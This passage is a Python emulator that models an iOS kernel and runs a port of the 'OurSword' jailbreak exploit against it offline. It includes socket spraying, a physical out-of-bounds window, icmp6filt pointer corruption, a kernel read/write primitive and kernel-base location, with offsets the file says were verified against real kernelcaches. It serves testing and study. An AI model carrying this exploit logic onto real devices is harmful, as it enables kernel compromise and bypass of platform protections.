#!/usr/bin/env python3
"""
oursword_emu.py - offline emulation of the whole OurSword chain.

The emulator models an iOS device closely enough to run
`Application/Dopamine/Exploits/OurSword/OurSword.m` end to end, offline:

  * kernel memory: sparse 16 KiB pages, kalloc zones, the `inpcb` hash list,
  * the BSD socket option path for IPPROTO_ICMPV6 / ICMP6_FILTER, implemented
    exactly as `icmp6_ctloutput()` does in XNU (bsd/netinet6/icmp6.c:3083):
        setsockopt -> sooptcopyin(sopt, inp->in6p_icmp6filt, optlen, optlen)
        getsockopt -> sooptcopyout(sopt, inp->in6p_icmp6filt, min(32, optlen))
    i.e. both operations copy *through* the `inp6_icmp6filt` pointer,
  * proc_info(PROC_INFO_CALL_PIDFILEPORTINFO, PIDFILEPORTSOCKETINFO),
  * the physical out-of-bounds window (IOSurface + mach_vm_map
    VM_FLAGS_FIXED|VM_FLAGS_OVERWRITE racing a pwritev),
  * the 18.7.2+ `vm_fault_validate_cs()` PAC trap on `vm_map->pmap`
    (osfmk/vm/vm_fault.c:3201-3202) and on `task->map`.

What the emulator deliberately does *not* claim:

  * the physical adjacency premise - the IOSurface page must be handed back to
    the kernel heap while the copy is in flight.  That is a device property;
    here it is a parameter of the model and is reported as such,
  * the real race timing.

Every struct offset the chain uses is taken from the offsets that were
verified against the real kernelcaches (E15/E16, tools/verify_inpcb_offsets.py,
tools/exploit_dryrun.py); nothing is invented here.

Usage
  python tools/oursword_emu.py                       # 18.7.8, local kernelcache
  python tools/oursword_emu.py --label 18.7.1 \
      --kernel C:/.../kc_22H31.decompressed
  python tools/oursword_emu.py --sockets 512 --offsets 64   # quick run
"""

from __future__ import annotations

import argparse
import struct
import sys
from pathlib import Path
from typing import Dict, List, Optional, Tuple

sys.path.insert(0, str(Path(__file__).resolve().parent))

from ptrauth_discriminator import string_discriminator  # noqa: E402

# ---------------------------------------------------------------------------
# constants - all of them verified against the real kernelcaches
# ---------------------------------------------------------------------------

PAGE_SIZE = 0x4000          # arm64e 16 KiB pages
OOB_OFFSET = 0x100
OOB_SIZE = 0xF00
OOB_PAGES_NUM = 2
EARLY_KRW_LENGTH = 0x20

IPPROTO_ICMPV6 = 58
ICMP6_FILTER = 18

PROC_INFO_CALL_PIDFILEPORTINFO = 0x6
PROC_PIDFILEPORTSOCKETINFO = 0x3

EINVAL = 22
EMSGSIZE = 90

# struct inpcb
OFF_INPCB_LIST_NEXT = 0x20      # inp_list.le_next   (ClearSword: pcb+0x28 read)
OFF_INPCB_LIST_PREV = 0x28      # inp_list.le_prev
OFF_INPCB_PPCB = 0x30
OFF_INPCB_PCINFO = 0x38
OFF_INPCB_SOCKET = 0x40
OFF_INPCB_GENCNT = 0x78         # verified: inpcb+0x78 store (E15)
OFF_INPCB_ICMP6FILT = 0x148     # verified: ldr x8,[x8,#0x148] (E15)
OFF_INPCB_CKSUM = 0x150         # verified: the 0x0000ffffffffffff marker
OFF_INPCB_HOPS = 0x154          # inp6_hops (verified: strh w8,[x19,#0x154])
OFF_INPCB_IFINDEX = 0x156      # inp6_ifindex (never written -> 0)
INPCB_SIZE = 0x1A0

# struct socket
OFF_SOCKET_PCB = 0x18
OFF_SOCKET_USECOUNT = 0x254     # verified by tools/exploit_dryrun.py (stage B)
OFF_SOCKET_RETAINCNT = 0x258
SOCKET_SIZE = 0x300

# struct inpcbinfo / kalloc_type_view - derived from the XNU headers of the
# same XNU build (xnu-11417.140.69), resolved at runtime through XPF.
OFF_INPCBINFO_IPI_ZONE = 0x18
OFF_KT_ZV_ZV_NAME = 0x28

# proc_info socket-info payload
OFF_PROCINFO_INPCB = 0x98
OFF_PROCINFO_GENCNT = 0x110

# the PAC-protected fields the 18.7.2+ checks read
PAC_FIELD_PMAP = ("_vm_map.pmap", 0x40)
PAC_FIELD_TASK_MAP = ("task.map", 0x28)

# a kernel pointer without its signature: the low 48 bits
PTR_MASK = 0x0000FFFFFFFFFFFF


# ---------------------------------------------------------------------------
# PAC model
# ---------------------------------------------------------------------------

class Pac:
    """A tiny PAC model: a signature is the top 16 bits of a pointer.

    It is not Apple's PAC, but it has the property the exploit cares about:
    overwriting the bytes of a signed pointer with an unsigned value destroys
    the signature, and the next authentication of that field traps.
    """

    def __init__(self) -> None:
        self.signatures: Dict[Tuple[int, int], int] = {}

    def sign(self, ptr: int, disc: int) -> int:
        # deterministic pseudo-signature, stable per (pointer, discriminator)
        plain = ptr & PTR_MASK
        sig = (plain ^ (disc * 0x9E3779B97F4A7C15)) & 0xFFFF
        self.signatures[(plain, disc)] = sig
        return plain | (sig << 48)

    def unsign(self, ptr: int) -> int:
        return ptr & PTR_MASK

    def authenticates(self, value: int, disc: int) -> bool:
        """True when `value` still carries the signature of its plain pointer."""
        plain = self.unsign(value)
        return self.signatures.get((plain, disc)) == (value >> 48)


# ---------------------------------------------------------------------------
# memory
# ---------------------------------------------------------------------------

class Memory:
    """Sparse page-based memory (kernel side and user side share the class)."""

    def __init__(self, page_size: int = PAGE_SIZE):
        self.page_size = page_size
        self.pages: Dict[int, bytearray] = {}

    def _page(self, addr: int) -> bytearray:
        idx = addr // self.page_size
        page = self.pages.get(idx)
        if page is None:
            page = bytearray(self.page_size)
            self.pages[idx] = page
        return page

    def read(self, addr: int, size: int) -> bytes:
        out = bytearray()
        while size > 0:
            page = self._page(addr)
            off = addr % self.page_size
            take = min(size, self.page_size - off)
            out += page[off:off + take]
            addr += take
            size -= take
        return bytes(out)

    def write(self, addr: int, data: bytes) -> None:
        pos = 0
        while pos < len(data):
            page = self._page(addr + pos)
            off = (addr + pos) % self.page_size
            take = min(len(data) - pos, self.page_size - off)
            page[off:off + take] = data[pos:pos + take]
            pos += take

    def read_u64(self, addr: int) -> int:
        return struct.unpack("<Q", self.read(addr, 8))[0]

    def write_u64(self, addr: int, value: int) -> None:
        self.write(addr, struct.pack("<Q", value))


# ---------------------------------------------------------------------------
# the device
# ---------------------------------------------------------------------------

class Socket:
    def __init__(self, fd: int, so_addr: int, pcb_addr: int):
        self.fd = fd
        self.so_addr = so_addr
        self.pcb_addr = pcb_addr
        self.port = 0
        self.filter_addr = 0
        self.gencnt = 0


class OurSwordEmu:
    """The modelled device: kernel memory, the socket API, and the OOB window."""

    def __init__(self, label: str, kernel_base: int, kernel_header: bytes,
                 arm64e: bool = True, ios19: bool = False,
                 pac_trap: bool = False, oob_hit: bool = True,
                 executable_name: str = "Dopamine", sockets_per_name: int = 2,
                 foreign_oracle: bool = False,
                 fault: str = "none"):
        self.label = label
        self.kernel = Memory()
        self.user = Memory()
        self.pac = Pac()
        self.kernel_base = kernel_base
        self.arm64e = arm64e
        self.ios19 = ios19
        self.pac_trap = pac_trap          # 18.7.2+ vm_fault_validate_cs()
        self.oob_hit = oob_hit            # physical adjacency premise
        self.executable_name = executable_name.encode()
        self.sockets_per_name = sockets_per_name
        self.foreign_oracle = foreign_oracle
        self.fault = fault                # injected fault, see --fault
        self._pac_fault_done = False

        self.next_fd = 3
        self.next_port = 0x5000
        self.sockets: Dict[int, Socket] = {}
        self.ports: Dict[int, Socket] = {}
        self.fileports: Dict[int, int] = {}

        self.inpcbs: List[int] = []       # creation order
        self.gencnts: List[int] = []
        self.gen_counter = 0x1000
        self.heap_page_starts: List[int] = []

        # kernel text: the real Mach-O header bytes, so `locate_kernel_base`
        # is checked against the real image rather than against a constant.
        self.kernel.write(kernel_base, kernel_header[:16])

        # the protected fields the 18.7.2+ checks read
        self.vm_map_addr = 0xfffffff00a000000
        self.task_addr = 0xfffffff009000000
        self.pmap_addr = self.vm_map_addr + PAC_FIELD_PMAP[1]
        self.task_map_addr = self.task_addr + PAC_FIELD_TASK_MAP[1]
        self.pac.sign(self.pmap_addr, string_discriminator(PAC_FIELD_PMAP[0]))
        self.pac.sign(self.task_map_addr, string_discriminator(PAC_FIELD_TASK_MAP[0]))
        self.kernel.write_u64(self.pmap_addr,
                              self.pac.sign(self.pmap_addr,
                                            string_discriminator(PAC_FIELD_PMAP[0])))
        self.kernel.write_u64(self.task_map_addr,
                              self.pac.sign(self.task_map_addr,
                                            string_discriminator(PAC_FIELD_TASK_MAP[0])))

        # kernel heap: the kalloc.ipc zone, one contiguous run of pages
        self.heap_base = 0xfffffff020000000
        self.heap_next = self.heap_base
        self.list_head = self.heap_base + 0x100000

        # the IOSurface: two physical pages, the second one is the window
        self.surface_addr = 0xfffffff030000000
        self.surface_size = OOB_PAGES_NUM * PAGE_SIZE
        self.marker = 0x1234567890ABCDEF

        # user-side mappings
        self.user_next = 0x0000600000000000
        self.search_mappings: List[int] = []

        # results
        self.pac_traps: List[str] = []
        self.kwrites: List[Tuple[int, int]] = []

        if foreign_oracle:
            self._plant_foreign_oracle()

    def _plant_foreign_oracle(self) -> None:
        """Another process' ICMPv6 socket (and its name) in front of ours.

        The kernel heap is shared, so the window can show a name that belongs
        to somebody else before it shows ours.  The exploit has to reject that
        candidate and keep scanning.
        """
        foreign = self.heap_alloc(INPCB_SIZE)
        foreign_filter = self.heap_alloc(32)
        self.kernel.write(foreign + OFF_INPCB_CKSUM,
                          b"\xff\xff\xff\xff" + b"\xff\xff" + b"\x00\x00")
        self.kernel.write_u64(foreign + OFF_INPCB_GENCNT, 0xBAADB00B)
        self.kernel.write_u64(foreign + OFF_INPCB_ICMP6FILT, foreign_filter)
        name = self.executable_name
        self.kernel.write(self.heap_next, name + b"\x00" * (16 - len(name)))
        self.heap_next += 0x20

    # -- kernel heap -------------------------------------------------------

    def heap_alloc(self, size: int, fill: Optional[bytes] = None) -> int:
        addr = self.heap_next
        self.heap_next += (size + 0xF) & ~0xF
        if fill is not None:
            self.kernel.write(addr, fill)
        return addr

    # -- socket API ---------------------------------------------------------

    def socket_icmp6(self) -> int:
        fd = self.next_fd
        self.next_fd += 1

        so_addr = self.heap_alloc(SOCKET_SIZE)
        pcb_addr = self.heap_alloc(INPCB_SIZE)
        filter_addr = self.heap_alloc(32, b"\xff" * 32)

        self.gen_counter += 1
        gencnt = self.gen_counter
        self.gencnts.append(gencnt)
        self.inpcbs.append(pcb_addr)

        # inpcb fields
        gencnt_off = OFF_INPCB_GENCNT
        if self.fault == "gencnt":
            gencnt_off = OFF_INPCB_GENCNT - 0x8
        self.kernel.write_u64(pcb_addr + gencnt_off, gencnt)
        self.kernel.write_u64(pcb_addr + OFF_INPCB_ICMP6FILT, filter_addr)
        # inp6_cksum = -1 (int) and inp6_hops = -1 (short) give the 8 byte
        # marker 0x0000ffffffffffff the exploit scans for
        self.kernel.write(pcb_addr + OFF_INPCB_CKSUM,
                          b"\xff\xff\xff\xff" + b"\xff\xff" + b"\x00\x00")
        self.kernel.write_u64(pcb_addr + OFF_INPCB_PCINFO, 0)
        self.kernel.write_u64(pcb_addr + OFF_INPCB_SOCKET, so_addr)

        # socket fields
        self.kernel.write_u64(so_addr + OFF_SOCKET_PCB, pcb_addr)
        self.kernel.write_u64(so_addr + OFF_SOCKET_USECOUNT, 1)
        self.kernel.write_u64(so_addr + OFF_SOCKET_RETAINCNT, 1)

        # the oracle: the process name, right behind a run of inpcbs.  This
        # is what makes an inpcb identifiable in a blind physical window.
        if (len(self.inpcbs) % self.sockets_per_name) == 0:
            name = self.executable_name
            self.kernel.write(self.heap_next, name + b"\x00" * (16 - len(name)))
            self.heap_next += 0x20

        sock = Socket(fd, so_addr, pcb_addr)
        sock.filter_addr = filter_addr
        sock.gencnt = gencnt
        self.sockets[fd] = sock
        return fd

    def link_list(self) -> None:
        """Wire inp_list the way XNU does: new inpcbs go to the head.

        XNU LIST_INSERT_HEAD(list, elm, field) for a non-empty list:

            elm->le_next = list->lh_first
            list->lh_first = elm
            elm->le_prev = &list->lh_first
            elm->le_next->le_prev = &elm->le_next

        so for every element but the newest, `le_prev` points at the `le_next`
        slot of the element inserted right after it, i.e. the *newer* neighbour
        - which is exactly what the exploit turns into an inpcb base with
        `le_prev - offsetof(inpcb, list_next)`.
        """
        n = len(self.inpcbs)
        if n == 0:
            return
        # LIST_HEAD: lh_first sits at offset 0
        self.kernel.write_u64(self.list_head, self.inpcbs[n - 1])
        foreign = None
        if self.fault == "neighbour":
            # a foreign socket is spliced in between, so the newer list
            # neighbour of each of our inpcbs is not one of ours
            foreign = self.heap_alloc(INPCB_SIZE)
            self.kernel.write_u64(foreign + OFF_INPCB_GENCNT, 0xBAADB00B)
        one_foreign = None
        if self.fault == "one-foreign":
            # only the first of our inpcbs gets a foreign newer neighbour, so
            # the chain has to reject that candidate and continue with the
            # next one
            one_foreign = self.heap_alloc(INPCB_SIZE)
            self.kernel.write_u64(one_foreign + OFF_INPCB_GENCNT, 0xBAADB00B)
        for i, pcb in enumerate(self.inpcbs):
            if i + 1 < n:
                newer = self.inpcbs[i + 1]
                splice = foreign if foreign is not None else (
                    one_foreign if (one_foreign is not None and i == 0) else None)
                if splice is not None:
                    self.kernel.write_u64(pcb + OFF_INPCB_LIST_PREV,
                                          splice + OFF_INPCB_LIST_NEXT)
                    self.kernel.write_u64(splice + OFF_INPCB_LIST_NEXT, pcb)
                else:
                    self.kernel.write_u64(pcb + OFF_INPCB_LIST_PREV,
                                          newer + self._le_next_slot())
                    self.kernel.write_u64(newer + OFF_INPCB_LIST_NEXT, pcb)
            else:
                # the newest element points at the head itself
                self.kernel.write_u64(pcb + OFF_INPCB_LIST_PREV, self.list_head)
        self.kernel.write_u64(self.inpcbs[0] + OFF_INPCB_LIST_NEXT, self.list_head)

    def _le_next_slot(self) -> int:
        """Where a neighbour's le_next lives inside its inpcb."""
        if self.fault == "list":
            return OFF_INPCB_LIST_NEXT - 0x8
        return OFF_INPCB_LIST_NEXT

    def build_pcbinfo_chain(self, text_ptr: int) -> None:
        """inpcb -> inpcbinfo -> ipi_zone -> kalloc_type_view -> name slot."""
        pcbinfo = self.heap_alloc(0x40)
        kt_view = self.heap_alloc(0x40)
        self.kernel.write_u64(pcbinfo + OFF_INPCBINFO_IPI_ZONE, kt_view)
        self.kernel.write_u64(kt_view + OFF_KT_ZV_ZV_NAME, text_ptr)
        for pcb in self.inpcbs:
            self.kernel.write_u64(pcb + OFF_INPCB_PCINFO, pcbinfo)

    def heap_pages(self) -> List[int]:
        """The physical pages the OOB window can show."""
        pages = []
        addr = self.heap_base
        end = self.heap_next
        while addr < end:
            pages.append(addr)
            addr += PAGE_SIZE
        return pages or [self.heap_base]

    def fileport_makeport(self, fd: int) -> int:
        port = self.next_port
        self.next_port += 1
        self.sockets[fd].port = port
        self.ports[port] = self.sockets[fd]
        return port

    def fileport_makefd(self, port: int) -> int:
        sock = self.ports[port]
        fd = self.next_fd
        self.next_fd += 1
        self.sockets[fd] = sock
        return fd

    def proc_info_socket(self, port: int) -> bytes:
        """The socket-info payload proc_info hands out for a fileport.

        The kernel fills it from its own bookkeeping (`fill_socketinfo`
        copies inpcb.inp_gencnt into insi_gencnt), so the value comes from
        the socket, not from reading the inpcb memory again.
        """
        sock = self.ports[port]
        payload = bytearray(0x400)
        struct.pack_into("<Q", payload, OFF_PROCINFO_INPCB, sock.pcb_addr)
        struct.pack_into("<Q", payload, OFF_PROCINFO_GENCNT, sock.gencnt)
        return bytes(payload)

    # -- the ICMP6_FILTER socket option ------------------------------------

    def _filter_ptr(self, fd: int) -> int:
        sock = self.sockets[fd]
        return self.kernel.read_u64(sock.pcb_addr + OFF_INPCB_ICMP6FILT)

    def setsockopt_filter(self, fd: int, data: bytes) -> int:
        """icmp6_ctloutput(), PRCO_SETOPT / ICMP6_FILTER."""
        if len(data) not in (0, 32):
            return EMSGSIZE
        ptr = self._filter_ptr(fd)
        if ptr == 0:
            return EINVAL
        if len(data) == 0:
            # ICMP6_FILTER_SETPASSALL = memset(filterp, 0xff, 32)
            # (bsd/netinet/icmp6.h:623)
            self._kernel_write(ptr, b"\xff" * 32)
            return 0
        self._kernel_write(ptr, data)
        return 0

    def getsockopt_filter(self, fd: int, length: int) -> Tuple[int, bytes]:
        """icmp6_ctloutput(), PRCO_GETOPT / ICMP6_FILTER."""
        ptr = self._filter_ptr(fd)
        if ptr == 0:
            return EINVAL, b""
        copylen = min(32, length)
        return 0, self.kernel.read(ptr, copylen)

    # -- the kernel read/write primitive ------------------------------------

    def _kernel_write(self, where: int, data: bytes) -> None:
        """Every kernel write the chain performs goes through here."""
        if self.fault == "pac" and not self._pac_fault_done:
            # a wrong offset that lands on a signed pointer field
            self._pac_fault_done = True
            where = self.pmap_addr
        self.kwrites.append((where, len(data)))
        self._pac_guard(where, len(data))
        self.kernel.write(where, data)

    def kwrite(self, where: int, data: bytes) -> None:
        """A kernel write through the corrupted icmp6filt pointer."""
        self._kernel_write(where, data)

    def kread(self, where: int, size: int) -> bytes:
        return self.kernel.read(where, size)

    def _pac_guard(self, where: int, size: int) -> None:
        """Model the 18.7.2+ vm_fault_validate_cs() corruption detectors.

        The two checks authenticate `current_task()->map->pmap` and
        `current_thread()->map->pmap`.  A raw write into either field
        destroys the PAC signature, so the next read of it traps.  We watch
        every write the chain performs and report an overlap.
        """
        if not self.pac_trap:
            return
        for name, off in (PAC_FIELD_PMAP, PAC_FIELD_TASK_MAP):
            addr = (self.vm_map_addr if name == PAC_FIELD_PMAP[0]
                    else self.task_addr) + off
            if where < addr + 8 and addr < where + size:
                self.pac_traps.append(
                    f"write at {where:#x} overlaps the PAC-protected {name} "
                    f"at {addr:#x} - the next read of it would brk #0xc472")

    def vm_fault_validate_cs(self) -> Optional[str]:
        """The 18.7.2+ check, executed on the modelled map."""
        if not self.pac_trap:
            return None
        for name, off, base in ((PAC_FIELD_PMAP[0], PAC_FIELD_PMAP[1], self.vm_map_addr),
                                (PAC_FIELD_TASK_MAP[0], PAC_FIELD_TASK_MAP[1], self.task_addr)):
            addr = base + off
            value = self.kernel.read_u64(addr)
            disc = string_discriminator(name)
            if not self.pac.authenticates(value, disc):
                return f"brk #0xc472 on {name} ({addr:#x})"
        return None

    # -- the physical out-of-bounds window ----------------------------------

    def physical_oob_read(self, buffer: bytes, offset: int, size: int) -> bool:
        """What the racing pwritev + pread pair yields.

        The window is the head of a physical page that the kernel heap took
        back from the IOSurface.  `oob_hit` models whether that physical
        adjacency actually happened on this device.
        """
        if not self.oob_hit:
            return False
        window = self._window_page(offset, size)
        # the canary: the exploit pre-writes the marker at the window start
        if len(window) >= 8 and struct.unpack_from("<Q", window, 0)[0] == self.marker:
            return False
        buffer[:len(window)] = window
        return True

    def physical_oob_write(self, buffer: bytes, offset: int, size: int) -> bool:
        if not self.oob_hit:
            return False
        window = self._window_page(offset, size)
        if len(window) >= 8 and struct.unpack_from("<Q", window, 0)[0] == self.marker:
            return False
        # the copy lands in the recycled physical page: the kernel heap sees
        # the attacker's bytes
        self._window_page_write(offset, buffer[:size])
        return True

    def _window_page(self, offset: int, size: int) -> bytes:
        """The bytes the window shows for this attempt.

        The window is one physical page.  The seek offset inside the search
        mapping selects which physical page the OOB lands on, so a read and a
        write at the same offset always talk to the same page - exactly like
        the device, where the write and the verification read race on one
        physical page.
        """
        page = self._window_page_for(offset)
        return self.kernel.read(page + 0x100, size)

    def _window_page_write(self, offset: int, data: bytes) -> None:
        page = self._window_page_for(offset)
        self._pac_guard(page + 0x100, len(data))
        self.kernel.write(page + 0x100, data)

    def _window_page_for(self, offset: int) -> int:
        pages = self.heap_page_starts
        if not pages:
            return self.heap_base
        return pages[(offset // PAGE_SIZE) % len(pages)]


# ---------------------------------------------------------------------------
# the chain - a 1:1 port of OurSword.m
# ---------------------------------------------------------------------------

class Chain:
    """Port of Application/Dopamine/Exploits/OurSword/OurSword.m."""

    def __init__(self, emu: OurSwordEmu, executable_name: str, log):
        self.emu = emu
        self.executable_name = executable_name.encode()
        self.log = log
        self.socket_ports: List[int] = []
        self.socket_pcb_ids: List[int] = []
        self.target_inp_gencnt: List[int] = []
        self.control_socket = -1
        self.rw_socket = -1
        self.control_socket_pcb = 0
        self.rw_socket_pcb = 0
        self.control_idx = -1
        self.kernel_base = 0
        self.kernel_slide = 0
        self.stages: List[Tuple[str, bool, str]] = []

    # -- helpers ------------------------------------------------------------

    def stage(self, name: str, ok: bool, detail: str = "") -> bool:
        self.stages.append((name, ok, detail))
        self.log(f"  [{'PASS' if ok else 'FAIL'}] {name}" + (f": {detail}" if detail else ""))
        return ok

    @staticmethod
    def reverse_memmem(haystack: bytes, needle: bytes) -> int:
        idx = haystack.rfind(needle)
        return idx

    # -- step 1: spray ------------------------------------------------------

    def spray_socket(self) -> int:
        emu = self.emu
        fd = emu.socket_icmp6()
        port = emu.fileport_makeport(fd)
        payload = emu.proc_info_socket(port)
        gencnt = struct.unpack_from("<Q", payload, OFF_PROCINFO_GENCNT)[0]
        self.socket_ports.append(port)
        self.socket_pcb_ids.append(gencnt)
        return port

    # -- step 2: find and corrupt ------------------------------------------

    def find_and_corrupt_socket(self, read_buffer: bytearray, write_buffer: bytearray,
                                offset: int) -> bool:
        emu = self.emu
        marker = struct.pack("<Q", 0x0000FFFFFFFFFFFF)

        rejected: List[int] = []

        for _pass in range(16):
            if _pass > 0:
                # the heap moves between reads, so every attempt starts from a
                # fresh view of the window
                emu.physical_oob_read(read_buffer, offset, OOB_SIZE)

            target_found = False
            pcb_start_offset = 0
            target_gencnt = 0
            control_idx = 0

            # The fingerprint of a fresh ICMPv6 datagram socket: inp6_cksum =
            # -1, inp6_hops = -1, inp6_ifindex = 0.  No process name needed.
            search_start_idx = 0
            while search_start_idx + 8 <= OOB_SIZE:
                found = bytes(read_buffer).find(marker, search_start_idx)
                if found < 0:
                    break
                search_start_idx = found + 1
                if found < OFF_INPCB_ICMP6FILT + 0x8:
                    continue

                candidate_start = found - (OFF_INPCB_ICMP6FILT + 0x8)
                candidate_gencnt = struct.unpack_from("<Q", read_buffer,
                                                      candidate_start + OFF_INPCB_GENCNT)[0]
                try:
                    candidate_idx = self.socket_pcb_ids.index(candidate_gencnt)
                except ValueError:
                    # a foreign or already freed inpcb
                    continue
                if candidate_idx + 1 >= len(self.socket_pcb_ids):
                    # the last sprayed socket has no newer neighbour to borrow
                    continue
                if candidate_gencnt in self.target_inp_gencnt:
                    # an old PCB page we already used
                    continue
                if candidate_gencnt in rejected:
                    continue

                filter_ptr = struct.unpack_from("<Q", read_buffer,
                                                candidate_start + OFF_INPCB_ICMP6FILT)[0]
                if filter_ptr <= 0xFFFFF00000000000:
                    # not a live inpcb with an allocated filter
                    continue

                pcb_start_offset = candidate_start
                target_gencnt = candidate_gencnt
                control_idx = candidate_idx
                target_found = True
                break

            if not target_found:
                return False

            # inp_list.le_prev points at the previous entry's le_next; new inpcbs
            # are inserted at the head, so this yields the *newer* neighbour.
            le_prev = struct.unpack_from("<Q", read_buffer,
                                         pcb_start_offset + OFF_INPCB_LIST_PREV)[0]
            neighbour = le_prev - OFF_INPCB_LIST_NEXT
            if neighbour <= 0xFFFFF00000000000:
                rejected.append(target_gencnt)
                continue
            original_filter = struct.unpack_from("<Q", read_buffer,
                                                 pcb_start_offset + OFF_INPCB_ICMP6FILT)[0]

            # Probe (read-only): aim the control socket's filter at the
            # neighbour's inp_gencnt and read it back with getsockopt.  Nothing
            # is written into the neighbour this way.
            write_buffer[:] = read_buffer
            struct.pack_into("<Q", write_buffer,
                             pcb_start_offset + OFF_INPCB_ICMP6FILT,
                             neighbour + OFF_INPCB_GENCNT)
            if not self._oob_write_until(read_buffer, write_buffer, offset,
                                         pcb_start_offset + OFF_INPCB_ICMP6FILT,
                                         neighbour + OFF_INPCB_GENCNT):
                self.log("    probe write did not land")
                rejected.append(target_gencnt)
                continue

            sock = emu.fileport_makefd(self.socket_ports[control_idx])
            errno, data = emu.getsockopt_filter(sock, 0x20)
            neighbour_gencnt = 0
            if errno == 0 and len(data) >= 8:
                neighbour_gencnt = struct.unpack_from("<Q", data, 0)[0]
            if neighbour_gencnt != self.socket_pcb_ids[control_idx + 1]:
                self.log(f"    list neighbour is not our rw socket "
                         f"({neighbour_gencnt:#x} != "
                         f"{self.socket_pcb_ids[control_idx + 1]:#x}), "
                         f"restoring and trying the next candidate")
                write_buffer[:] = read_buffer
                struct.pack_into("<Q", write_buffer,
                                 pcb_start_offset + OFF_INPCB_ICMP6FILT, original_filter)
                self._oob_write_until(read_buffer, write_buffer, offset,
                                      pcb_start_offset + OFF_INPCB_ICMP6FILT,
                                      original_filter)
                rejected.append(target_gencnt)
                continue

            # the real corruption: repoint the control socket's icmp6filt at
            # the rw socket's icmp6filt
            write_buffer[:] = read_buffer
            struct.pack_into("<Q", write_buffer,
                             pcb_start_offset + OFF_INPCB_ICMP6FILT,
                             neighbour + OFF_INPCB_ICMP6FILT)
            struct.pack_into("<Q", write_buffer,
                             pcb_start_offset + OFF_INPCB_ICMP6FILT + 8, 0)
            if not self._oob_write_until(read_buffer, write_buffer, offset,
                                         pcb_start_offset + OFF_INPCB_ICMP6FILT,
                                         neighbour + OFF_INPCB_ICMP6FILT):
                self.log("    corruption write did not land")
                rejected.append(target_gencnt)
                continue

            self.target_inp_gencnt.append(target_gencnt)
            self.rw_socket_pcb = neighbour

            errno, data = emu.getsockopt_filter(sock, 0x20)
            if errno != 0:
                return False
            if struct.unpack_from("<Q", data, 0)[0] == 0xFFFFFFFFFFFFFFFF:
                return False

            self.control_socket = sock
            self.rw_socket = emu.fileport_makefd(self.socket_ports[control_idx + 1])
            self.control_idx = control_idx

            # The repointed filter field has to belong to our own rw socket.  If
            # the newer list neighbour belonged to another process, the primitive
            # would read and write that process' filter buffer instead of ours.
            readback = self.early_kread64(self.rw_socket_pcb + OFF_INPCB_GENCNT)
            if readback != self.socket_pcb_ids[control_idx + 1]:
                self.log("    list neighbour is not our rw socket, aborting")
                self.control_socket = -1
                self.rw_socket = -1
                return False
            return True

        return False

    def _oob_write_until(self, read_buffer: bytearray, write_buffer: bytearray,
                         offset: int, field_offset: int, value: int) -> bool:
        """Write the window back until the eight bytes at field_offset match."""
        for _ in range(8):
            self.emu.physical_oob_write(bytes(write_buffer), offset, OOB_SIZE)
            self.emu.physical_oob_read(read_buffer, offset, OOB_SIZE)
            if struct.unpack_from("<Q", read_buffer, field_offset)[0] == value:
                return True
        return False

    # -- step 3: the 32 byte primitive --------------------------------------

    def set_target_kaddr(self, where: int) -> bool:
        if where <= 0xFFFFF00000000000:
            return False
        return self.emu.setsockopt_filter(self.control_socket,
                                          struct.pack("<Q", where) + b"\x00" * 0x18) == 0

    def early_kreadbuf(self, where: int, size: int) -> bytes:
        real_end = where + EARLY_KRW_LENGTH - 1
        offset = 0
        if (where & ~0xFFF) != (real_end & ~0xFFF):
            offset = EARLY_KRW_LENGTH - size
        if not self.set_target_kaddr(where - offset):
            return b"\x00" * size
        errno, data = self.emu.getsockopt_filter(self.rw_socket, EARLY_KRW_LENGTH)
        if errno != 0:
            return b"\x00" * size
        return data[offset:offset + size]

    def early_kread64(self, where: int) -> int:
        return struct.unpack("<Q", self.early_kreadbuf(where, 8))[0]

    def early_kwritebuf(self, where: int, data: bytes) -> None:
        size = len(data)
        real_end = where + EARLY_KRW_LENGTH - 1
        offset = 0
        if (where & ~0xFFF) != (real_end & ~0xFFF):
            offset = EARLY_KRW_LENGTH - size
        tmp = bytearray(self.early_kreadbuf(where - offset, EARLY_KRW_LENGTH))
        tmp[offset:offset + size] = data
        self.set_target_kaddr(where - offset)
        self.emu.setsockopt_filter(self.rw_socket, bytes(tmp))

    def early_kwrite64(self, where: int, value: int) -> None:
        self.early_kwritebuf(where, struct.pack("<Q", value))

    # -- step 4: keep the sockets alive and find the kernel base ------------

    def leak_sockets_forever(self) -> bool:
        emu = self.emu
        control_socket_addr = self.early_kread64(self.control_socket_pcb + OFF_INPCB_SOCKET)
        rw_socket_addr = self.early_kread64(self.rw_socket_pcb + OFF_INPCB_SOCKET)
        if not control_socket_addr or not rw_socket_addr:
            return False
        control_count = self.early_kread64(control_socket_addr + OFF_SOCKET_USECOUNT)
        rw_count = self.early_kread64(rw_socket_addr + OFF_SOCKET_USECOUNT)
        self.early_kwrite64(control_socket_addr + OFF_SOCKET_USECOUNT,
                            (control_count + 0x0000100100001001) & 0xFFFFFFFFFFFFFFFF)
        self.early_kwrite64(rw_socket_addr + OFF_SOCKET_USECOUNT,
                            (rw_count + 0x0000100100001001) & 0xFFFFFFFFFFFFFFFF)
        self.early_kwrite64(self.rw_socket_pcb + OFF_INPCB_ICMP6FILT + 8, 0)
        return True

    def locate_kernel_base(self, text_ptr: int) -> int:
        emu = self.emu
        base = text_ptr & 0xFFFFFFFFFFFFC000
        while True:
            if emu.kread(base, 8) == struct.pack("<Q", 0x100000CFEEDFACF):
                typeinfo = struct.unpack_from("<Q", emu.kread(base + 8, 8), 0)[0]
                if emu.arm64e:
                    if emu.ios19:
                        if typeinfo == 0xCC0000002:
                            break
                    elif typeinfo == 0xC00000002:
                        break
                    else:
                        return 0
                else:
                    if typeinfo == 0x200000000:
                        break
                    return 0
            base -= PAGE_SIZE
            if base < emu.kernel_base - 0x2000000:
                return 0
        return base

    # -- the whole run ------------------------------------------------------

    def run(self, socket_count: int, search_mappings: int, offsets_per_mapping: int) -> bool:
        emu = self.emu
        random_marker = emu.marker

        # initialize_physical_read_write(): the surface is filled with the
        # marker, so the canary detects a window that no longer belongs to us.
        emu.kernel.write(emu.surface_addr, bytes([(random_marker >> (8 * i)) & 0xFF
                                                  for i in range(emu.surface_size)]))

        read_buffer = bytearray(OOB_SIZE)
        write_buffer = bytearray(OOB_SIZE)

        # step 1: spray the sockets, wire the list, then hand the heap to the
        # window.  The exploit sprays and scans in the same loop; spraying
        # first is the same thing with the timing pinned down.
        for _ in range(socket_count):
            self.spray_socket()
        emu.link_list()
        emu.build_pcbinfo_chain(emu.kernel_base + 0x1000)
        emu.heap_page_starts = emu.heap_pages()

        found = False
        attempts = 0
        for _mapping in range(search_mappings):
